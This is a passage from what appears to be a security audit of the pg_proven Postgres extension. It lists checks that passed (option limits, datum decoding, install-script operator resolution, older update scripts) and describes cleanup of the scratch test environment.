- **Extreme options:** `lists = 2000000000`, `coded_dims` and `sketch_dims = 100000`, `build_threads = 1024`, `proven.k = 1000000` and `proven.probes = 2147483647` were all handled. Builds are capped by `max_parallel_workers` and `proven.max_build_threads`.
- **Datum decoding** (`floats`, `src/am.rs:380`): checks each pgvector header against the datum's length, and sparse indices against the dimension. Type confusion is possible only through T6.
- **`calibrate_with`:** the validator only parses. The query runs only as the owner (by hand, or in the worker under SRO and read-only).
- **Install script elsewhere:** `CREATE OPERATOR ... RESTRICT = contsel` and the opclasses' built-in operators (`<`, `=`, `@>` on int, text, jsonb, anyarray, enum) resolve to pg_catalog first by exact signature. `FOR ORDER BY float_ops` finds pg_catalog's btree family first. `@extschema@` substitution is protected by Postgres's `check_substitution_name`.
- **Older scripts:** `pg_proven--0.1.0.sql` and `--0.2.0.sql` exist in the pg-T22 tree but not in `pkg-c2`. The 0.2.0 script names C symbols that the current `.so` does not export. The 0.1.0 to 0.2.0 and 0.2.0 to 0.3.0 update scripts carry T4 and T5.

## Cleanup

The scratch cluster was stopped, and `/dev/shm/audit` and `/root/vecbench/pg-audit` were removed after the tests. No other cluster, port, process or directory was touched. Nothing was built.
